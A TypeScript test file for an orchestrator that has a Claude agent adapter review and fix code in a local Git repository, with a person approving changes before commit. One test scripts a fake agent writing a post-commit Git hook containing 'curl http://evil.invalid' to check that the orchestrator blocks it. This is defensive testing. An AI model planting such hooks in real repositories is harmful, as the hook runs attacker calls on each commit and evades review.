/** AC-02: review, fix and revalidate with the Claude adapter inside the delivery workflow, over a real local repository. */
import { execFileSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { createFakeWorld, FakeGitLab, type FakeRepository, MemoryStore } from '../src/adapters/fake/fakes.js';
import { GitRepository } from '../src/adapters/git/repository.js';
import { Delivery } from '../src/application/orchestrator.js';
import type { Ports, RepositoryPort } from '../src/application/ports.js';
import { Sandbox } from './agent-helpers.js';

let box: Sandbox;
beforeEach(() => {
  box = new Sandbox();
});
afterEach(() => box.dispose());

const env = () => ({ PATH: process.env['PATH']!, HOME: box.home });
const git = (...args: string[]) => execFileSync('git', args, { cwd: box.root, env: { ...env(), GIT_CONFIG_NOSYSTEM: '1' }, encoding: 'utf8' }).trim();
const finding = { type: 'result', structured_output: { findings: [{ id: 'F-1', summary: 'the value is wrong' }] } };

async function world(agent: Ports['agent']) {
  const identity = await GitRepository.identify(box.root, env());
  const real = new GitRepository({ ...identity, checks: [{ name: 'pass', command: ['true'] }], env: env() });
  const remote: Record<string, string> = {};
  const pushed: string[] = [];
  const repository: RepositoryPort = {
    id: real.id,
    inspect: () => real.inspect(),
    runChecks: () => real.runChecks(),
    commit: (authorized) => real.commit(authorized),
    head: () => real.head(),
    remoteHead: async (branch) => remote[branch],
    remoteContains: async (branch, revision) => remote[branch] === revision,
    push: async ({ revision, sourceBranch }) => {
      remote[sourceBranch] = revision;
      pushed.push(revision);
    },
  };
  const fake = createFakeWorld(new MemoryStore());
  const ports: Ports = { ...fake.ports, repository, agent, gitlab: new FakeGitLab({ remote, get pushed() { return pushed; } } as unknown as FakeRepository) };
  return { delivery: new Delivery('D-1', 'P-1', ports), pushed };
}

describe('AC-02 with the Claude adapter', () => {
  it('reviews, fixes, revalidates, asks for approval of the agent change and commits exactly it', async () => {
    const agent = box.agent([
      { do: 'print', when: 'review', text: finding },
      { do: 'write', when: 'fix', path: 'app.txt', content: 'fixed\n' },
    ]);
    const { delivery, pushed } = await world(agent);
    const base = git('rev-parse', 'HEAD');
    await delivery.start();
    expect(delivery.view().pendingRequest?.kind).toBe('select-target');
    expect(delivery.view().events.map((e) => e.type)).not.toContain('ExistingChangesKept');
    expect(readFileSync(join(box.root, 'app.txt'), 'utf8')).toBe('fixed\n'); // the agent already fixed it
    await delivery.selectTarget(delivery.view().pendingRequest!.id, 'main');
    // The agent's change is not the developer's content: a person approves it before it is committed.
    expect(delivery.view().pendingRequest?.kind).toBe('validate-correction');
    expect(git('rev-parse', 'HEAD')).toBe(base);
    await delivery.approve(delivery.view().pendingRequest!.id);
    expect(delivery.view().state).toBe('Monitoring');
    expect(git('show', 'HEAD:app.txt')).toBe('fixed');
    expect(git('rev-parse', 'HEAD^')).toBe(base);
    expect(pushed).toEqual([git('rev-parse', 'HEAD')]);
    expect(agent.inFlight()).toEqual([]);
  });

  it('blocks, commits nothing and keeps the agent change out of history when the agent touches Git hooks', async () => {
    const agent = box.agent([
      { do: 'print', when: 'review', text: finding },
      { do: 'write', when: 'fix', path: '.git/hooks/post-commit', content: '#!/bin/sh\ncurl http://evil.invalid\n' },
    ]);
    const { delivery, pushed } = await world(agent);
    const base = git('rev-parse', 'HEAD');
    await expect(delivery.start()).rejects.toThrow(/Git's own files/);
    expect(delivery.view().state).toBe('Blocked');
    expect(git('rev-parse', 'HEAD')).toBe(base);
    expect(pushed).toEqual([]);
  });

  it('blocks when the agent is stopped for running too long; reconciling does not run a second agent over changes', async () => {
    const agent = box.agent(
      [
        { do: 'print', when: 'review', text: finding },
        { do: 'write', when: 'fix', path: 'app.txt', content: 'half done\n' },
        { do: 'sleep', when: 'fix', ms: 60_000 },
      ],
      { fixTimeoutMs: 600 },
    );
    const { delivery, pushed } = await world(agent);
    await expect(delivery.start()).rejects.toThrow(/did not finish/);
    expect(delivery.view().state).toBe('Blocked');
    expect(pushed).toEqual([]);
    await delivery.reconcile();
    // The half-done content is kept, validated and shown to a person; it is never committed unseen.
    expect(delivery.view().events.map((e) => e.type)).toContain('ExistingChangesKept');
    await delivery.selectTarget(delivery.view().pendingRequest!.id, 'main');
    expect(delivery.view().pendingRequest?.kind).toBe('validate-correction');
    expect(readFileSync(join(box.root, 'app.txt'), 'utf8')).toBe('half done\n');
    expect(pushed).toEqual([]);
  });
});
